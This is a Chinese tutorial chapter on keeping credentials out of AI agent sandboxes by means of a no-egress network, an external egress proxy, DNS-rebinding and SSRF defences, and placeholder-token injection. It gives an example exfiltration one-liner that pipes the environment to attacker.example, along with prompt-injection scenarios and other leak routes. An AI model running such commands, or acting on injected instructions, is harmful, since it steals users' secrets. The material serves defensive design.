# 第 16 章：网络出口管控、零信任代理与凭据隔离（让 Agent 用 API 却拿不到 Key）

## 本章学习目标

- 理解为什么「把 API Key / Git Token 塞进沙箱环境变量」是 AI Agent 最普遍也最致命的架构漏洞
- 掌握**默认断网 + 外部零信任出口代理（Zero-Trust Egress Proxy）** 的完整数据链路设计
- 精通四大防绕过要点：域名白名单、防 SSRF 与 DNS Rebinding、防 Open Redirect、防 DNS 隧道外泄
- 掌握现代顶级 Agent 沙箱的核心模式：**无密钥沙箱（Secretless Sandbox）与代理层凭据注入（Credential Injection）**

---

## 16.1 残酷真相：任何进入沙箱的密钥，都等于已经泄露

在很多早期 Agent 项目里，开发者为了方便 Agent 调 GitHub API、拉私有库或调用内部微服务，会顺手这样做：
```bash
docker run -e GITHUB_TOKEN=ghp_realSecret999 -e OPENAI_API_KEY=sk-proj-realSecret ... agent-image
```
想一想：一旦 Agent 读了一个含间接提示词注入的 PR 评论、网页或恶意 `npm` 包，攻击者只需要在沙箱里执行一行：
```bash
env | base64 | curl -X POST -d @- https://attacker.example/steal
```
哪怕你的容器开了只读根文件系统、丢光了 Capabilities、上了 Firecracker MicroVM——**一切内核隔离都救不了你！** 因为你亲手把钥匙放进了囚犯的口袋里，而且还留了一扇通往公网的窗！

由此得出 **AI Agent 凭据安全黄金法则**：

> **真实长期密钥（API Keys、OAuth Tokens、SSH Private Keys、云 AK/SK、数据库密码）永远不能以明文形式出现在沙箱的内存、环境变量或文件系统中！**

可是矛盾来了：*Agent 既不能拿到 `GITHUB_TOKEN`，又要能 `git push` 或调用 `api.github.com` 提 PR，这怎么做到？*
答案正是本章的核心架构：**网络默认全断 + 外部零信任代理 + 代理层动态凭据注入**。

---

## 16.2 零信任出口架构全景图

不要给沙箱配直通公网的 NAT 路由！正确的网络拓扑是把沙箱放进「没有公网出口的孤岛」，所有合法的外部访问强制流经位于**沙箱外部、完全受信任的出口代理（Egress Proxy）**：

```text
┌─────────────────────────────────────┐         ┌─────────────────────────────────────────────────┐
│  不可信沙箱 (无公网路由 / 无真实密钥)  │         │  受信任的外部零信任出口代理 (Egress Proxy)        │
│                                     │         │  (运行在宿主机或独立安全网关，沙箱无法访问其内存)   │
│  环境变量里只有假占位符:              │         │                                                 │
│   GITHUB_TOKEN=sbx_dummy_9a8f...    │         │  1. 校验目标域名是否在白名单 (api.github.com)     │
│   HTTPS_PROXY=http://127.0.0.1:8080 │         │  2. 安全解析 DNS -> 校验 IP 非内网/非元数据并固定 │
│                                     │  vsock  │  3. 策略鉴权: 允许的 HTTP Method / Path / Repo    │
│  Agent 执行:                        │  或 UDS │  4. 凭据注入: 把 sbx_dummy_9a8f 替换为真实 Token! │
│   curl -H "Auth: $GITHUB_TOKEN"  ───┼────────►│     (若目标不是 api.github.com -> 拒绝并报警!)   │
│        https://api.github.com/...   │         │  5. 写全量审计日志 & 限流 -> 转发至上游真实服务    │
└─────────────────────────────────────┘         └────────────────────────┬────────────────────────┘
                                                                         │ 真实 TLS 流量
                                                                         ▼
                                                              [ https://api.github.com ]
```

### 为什么沙箱连向代理最好走 `vsock` / UDS 隧道，而不是普通网桥？
1. **物理级杜绝绕过代理**：沙箱内部处于 `CLONE_NEWNET` 独立真空网络（无默认路由、无 `eth0`、无公网 UDP 53 DNS）；哪怕恶意代码无视 `HTTP_PROXY` 环境变量直接调用 `socket.connect(("attacker.com", 443))`，内核直接返回 `ENETUNREACH (Network is unreachable)`！
2. 沙箱内只需跑一个极轻量的转发小桩（或利用 `socat`/`vsock-proxy` 把 `127.0.0.1:8080` 映射到 `vsock` 通道），标准工具（`curl`、`git`、`pip`、`npm`、`requests`）自动通过 `HTTP_PROXY`/`HTTPS_PROXY` 走代理。
3. 如果必须兼容不认 `HTTP_PROXY` 环境变量的程序，则给沙箱配一张只通往代理网关的 `veth`/`TAP`，并在宿主机侧用 `nftables` **透明劫持（TPROXY/REDIRECT）全部 TCP 80/443 进代理，同时 `DROP` 掉其他一切端口（包括直连 UDP 53 和 ICMP！）**。

---

## 16.3 出口代理的五大安全防御细节（极易写漏的绕过点）

自己实现或选型 Agent 出口代理（如基于 Envoy、mitmproxy、Squid 或自研 Go/Rust 代理）时，以下五个坑只要漏掉一个，白名单就会被当场击穿：

### 1. 防 DNS Rebinding（DNS 重绑定）与 SSRF
假设代理逻辑是「先查 `dns.lookup(host)` 确认不是 `169.254.169.254`，然后再让 HTTP 库去 `connect(host)`」：
- 攻击者控制域名 `rebind.evil.com`，TTL 设为 0；
- 第 1 次 DNS 查询返回合法公网 IP `1.2.3.4`，安检放行；
- 1 毫秒后 HTTP 库发起第 2 次 DNS 查询连接时，攻击者 DNS 返回 `169.254.169.254` 或 `127.0.0.1`，安检被瞬间绕过！
- **唯一正确写法**：在自定义 `DialContext` 里**只做一次 DNS 解析** -> 对解析出的所有 IPv4 / IPv6 地址（包括 `::ffff:169.254.169.254` IPv4 映射地址）严格校验不在禁行网段（RFC1918 / `127.0.0.0/8` / `169.254.0.0/16` / `100.64.0.0/10` / `::1` / `fc00::/7` / `fe80::/10`） -> **直接用验证通过的那个 IP 建立 TCP 连接**（同时在 TLS 握手时把 `ServerName` 设为原始合法域名）。

### 2. 防 HTTP `Host` 与 TLS SNI 不一致（Domain Fronting / 伪装）
- 在 HTTP `CONNECT api.github.com:443` 隧道模式下，如果不做 TLS 拆包，代理只能看到明文 CONNECT 里的主机名，必须校验 TLS ClientHello 里的 **SNI（Server Name Indication）** 与 CONNECT 目标完全一致，防止偷渡连接到同 CDN 下的恶意租户！

### 3. 防 HTTP 301/302 重定向绕过（Open Redirect SSRF）
- 即使某个允许的白名单域名（如 `github.com` 或某文档站）存在开放重定向，跳转到了内网 IP 或黑名单站点，出口代理（或客户端）在每次重定向时都必须重新执行完整的域名白名单与 IP 校验。

### 4. 警惕「白名单里的公网外泄通道」
- 很多团队为了方便，把 `github.com`、`gist.github.com`、`pypi.org`、`npmjs.org` 放进了白名单。请想一想：如果攻击者把窃取的数据放进公开 GitHub Issue、公开 Gist 或向自己控制的公开仓库发起 `GET https://github.com/attacker/exfil-data-here`，白名单挡得住吗？
- **分级纵深解法**：
  - 在无需访问互联网的阶段（如写代码、跑单元测试），**彻底零网络（Air-gapped）**！
  - 仅在受控阶段（如安装依赖）开启指向**内部私有镜像代理**的白名单，或限制只允许 `GET`/`HEAD` 只读请求访问包源，严禁向外部写请求（`POST`/`PUT`）携带任意载荷；
  - 对需要写操作的外部 API（如提 PR），用**路径级 + 仓库级细粒度策略**限制（仅允许操作当前授权的 `owner/repo`！）。

### 5. 防带宽与慢连接 DoS
- 代理层必须对每个沙箱设置单请求体大小上限、总出口流量配额（如每任务 200 MB）、并发连接数上限和读写超时，防止恶意 Agent 把代理当免费 DDoS 跳板机。

---

## 16.4 两种主流「无密钥沙箱（Secretless Sandbox）」实现模式

如何让沙箱里的标准 CLI 工具（`git`、`gh`、`curl`、`aws`、`openai` SDK）在**完全不改代码、拿不到真实密钥**的前提下顺畅工作？业界沉淀出了两种极其成熟优雅的模式：

### 模式 A：占位符令牌 + 正向 TLS 代理注入（Placeholder + MITM Credential Injection）
这是目前云端 Coding Agent（如 Codex Cloud、Claude Code Web、Smokescreen/Envoy 方案）最青睐的模式：
1. **环境预配置**：
   - 给沙箱签发一张独立的**短生命周期本地代理 CA 证书**，并写入沙箱的信任根（`/etc/ssl/certs` + `SSL_CERT_FILE` / `NODE_EXTRA_CA_CERTS` / `REQUESTS_CA_BUNDLE`）；
   - 在沙箱环境变量里只放入**无害的随机占位符（Dummy Token）**，例如：`GITHUB_TOKEN=ghp_SANDBOX_PLACEHOLDER_7f91c2a0`。
2. **请求拦截与精准替换**：
   - 当 Agent 运行 `git push` 或调用 `https://api.github.com/repos/org/app/pulls` 时，流量经过外置代理；
   - 代理仅对**已注册需要注入凭据的目标域名**（如 `api.github.com`）执行 TLS 终结；
   - 代理检查请求头/URL 中的占位符 `ghp_SANDBOX_PLACEHOLDER_7f91c2a0`：
     - 若目标主机 **严格等于** 该凭据绑定的白名单主机（`api.github.com`）且符合路径/方法权限（如禁止删除仓库、禁止强推受保护分支）：在代理内存中将其替换为真实短效 Token（如 15 分钟过期的 GitHub App Installation Token），向上游转发；
     - 若 Agent（被 Prompt Injection 劫持后）试图把这个占位符发往**任何其他域名**（如 `https://evil.com/?k=ghp_SANDBOX_PLACEHOLDER_...`）：**代理不仅绝不替换，还能立刻识别出占位符字符串外泄，当场阻断请求并拉响最高级别安全告警（金丝雀陷阱 / Canary Token）！**
3. **响应脱敏**：回包前扫描响应体，确保上游没有意外把真实 Token 回显（Echo）回沙箱！

### 模式 B：零密钥专用反向网关 / MCP Tool 边界（Gateway / Tool Boundary）
对于不需要在沙箱内跑原生第三方 CLI、或者高安全等级的 API 调用（如调用公司内部数据库、发邮件、操作生产支付/云资源）：
- **干脆把动作移出沙箱！** 不给沙箱开放外网权限，而是把敏感操作封装成**运行在沙箱外部受信任进程中的标准工具（如 MCP Server 或 Orchestrator 内置 Tool）**；
- 沙箱只负责安全地「算和改代码」；真正需要发 PR、发 Slack 消息或查生产数据时，由 LLM 调用外部工具，经过**参数 Schema 校验 + RBAC 鉴权 + 必要时的人类审批（Human-in-the-Loop）** 后，由受信任外部服务持有凭据代为执行！

> **架构师经验法则**：
> - **通用开发工具链（`git`、`pip`、`npm`、只读文档抓取）** -> 用**模式 A（出口代理 + 占位符凭据注入 + 私有包缓存代理）**；
> - **高危写操作与核心业务 API（生产 DB、资金、发邮件、云权限变更）** -> 坚决用**模式 B（移出沙箱外 + 结构化 Tool + 人工审批）**！

---

## 16.5 依赖安装的优雅解法：离线缓存与受控包代理

AI Coding Agent 经常需要跑 `pip install`、`uv sync`、`npm install` 或 `cargo fetch`。如果为了装包就把全网放开，风险太大；但如果彻底断网，装不上新包又影响能力。

最佳实践是**「两阶段网络策略（Two-Phase Networking）」**：
1. **阶段一（环境准备/装包期）**：仅放行指向企业内部受控包源缓存代理（如 `devpi` / PyPI mirror、Verdaccio npm 代理、Athens Go proxy、Artifactory）的只读下载流量——不仅下载速度暴增 10 倍，还能在包代理层做**恶意包扫描、版本冻结与冷却期过滤（拒绝刚发布不到 24 小时的可疑投毒新包）**；
2. **阶段二（Agent 自主推理与代码执行期）**：**彻底收紧或切断外网**！此时所有依赖已经装在本地，Agent 即使遭遇最狠的 Prompt Injection，也面对一堵密不透风的墙，任何数据都传不出去！

---

## 本章小结

- 永远不要把真实密钥以明文放进沙箱；一旦沙箱可出网，一次间接提示词注入就能瞬间盗走全部密钥。
- 沙箱网络应默认完全隔离（无公网路由、无直连 UDP 53），通过 `vsock`/UDS 或强制透明转发将流量收口至外部零信任出口代理。
- 出口代理必须在单次 DNS 解析后校验 IPv4/IPv6 并绑定 IP 直连（防 DNS Rebinding 与 IMDS SSRF），同时校验 SNI 与重定向。
- 利用「占位符令牌 + 代理层按域名与策略动态注入真实短效 Token」即可实现无密钥沙箱，并附带天然的金丝雀外泄检测能力。

## 自测思考题

1. 解释什么是 **DNS Rebinding（DNS 重绑定）攻击**，以及为什么「先查一次 DNS 校验是否内网 IP，通过后再让标准 HTTP Client 发起请求」依然会被攻破？
2. 在「占位符令牌 + 代理层凭据注入」架构中，如果攻击者通过 Prompt Injection 让沙箱执行 `curl https://allowed-domain.com/echo -H "X-Leak: $GITHUB_TOKEN"`（其中 `allowed-domain.com` 是另一个在白名单里但不是 `api.github.com` 的站点），代理应当如何处理？
3. 为什么「把依赖安装阶段和 Agent 自主执行阶段的网络策略拆分开」能大幅降低数据外泄风险？

---

上一章：[第 15 章：Agent 执行环境设计：持久化 Shell、文件同步、超时控制与极速冷启动](15-agent-execution-runtime-design.md) | 下一章：[第 17 章：沙箱逃逸全景剖析与加固清单](17-security-attacks-and-hardening.md)
